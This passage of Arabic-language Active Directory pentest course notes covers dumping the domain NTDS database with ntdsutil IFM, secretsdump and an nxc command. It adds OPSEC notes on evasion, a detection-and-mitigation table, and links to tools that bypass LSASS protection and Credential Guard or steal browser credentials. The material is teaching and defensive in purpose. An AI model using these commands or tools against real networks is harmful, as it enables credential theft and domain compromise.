📌 **الشرح:** `ntdsutil ... ifm` (Install-From-Media) أنضف طريقة — مايكروسوفت نفسها بتستخدمها. بعدها `secretsdump -ntds` بيطلّع **كل** يوزرز الدومين بهاشاتهم (بما فيهم `krbtgt` للـ Golden Ticket). من Linux مباشرة: `nxc smb <dc> -u <DA> -p <pw> --ntds`.

🕵️ **OPSEC:** 🟡 أهدى من DCSync من ناحية network signatures (مفيش DRSUAPI من جهاز غريب)، بس إنشاء shadow copy و `ntdsutil` على DC بيتسجّلوا (Event 325/327، 8222). محتاج تكون أدمن على الـ DC أصلًا.

---

# 🛡️ الكشف والحماية

| التقنية | الكشف | الحماية |
|---|---|---|
| **LSASS dump** | فتح handle على LSASS (Sysmon 10)، EDR | **RunAsPPL**، **Credential Guard**، ASR rule لـ LSASS |
| **LSA Secrets / SAM** | قراءة الـ hives | **gMSA** بدل حسابات خدمات بباسوردات، LAPS للـ local admin |
| **Service Tickets** | 4769 غريبة | Tiering: ماتخليش tier-0 يعمل logon على أجهزة أقل |
| **DCSync** | MDI (replication من مش-DC)، 4662 | راقب صلاحيات Replication على الـ domain root |

> 💡 **أهم مبدأ (من الكورس):** أسهل كشف لكل ده = **وصول من tier أقل لـ asset أعلى** (مثلًا DA بيعمل logon على سيرفر عادي، أو حساب سيرفر بيكلّم الـ DC بطريقة غريبة). الحماية الحقيقية: **Tiering / Enterprise Access Model** + **Protected Users** + منع الأدمنز من الـ logon على أجهزة الـ tiers الأقل.

---

# 📚 المراجع

- [Microsoft – How Credential Guard works](https://learn.microsoft.com/en-us/windows/security/identity-protection/credential-guard/how-it-works) · [Considerations and known issues](https://learn.microsoft.com/en-us/windows/security/identity-protection/credential-guard/considerations-known-issues) · [Rubeus – tgtdeleg](https://github.com/GhostPack/Rubeus#tgtdeleg)
- [nanodump](https://github.com/fortra/nanodump) · [PPLBlade](https://github.com/tastypepperoni/PPLBlade) · [Unit42 – Bypassing PPL](https://unit42.paloaltonetworks.com/bypassing-windows-ppl-pplhost/) — LSASS dump تحت الحماية
- [BypassCredGuard](https://github.com/wh0amitz/BypassCredGuard) · [NativeBypassCredGuard](https://github.com/ricardojoserf/NativeBypassCredGuard) — تخطّي Credential Guard
- [HackBrowserData](https://github.com/moonD4rk/HackBrowserData) — credentials المتصفحات

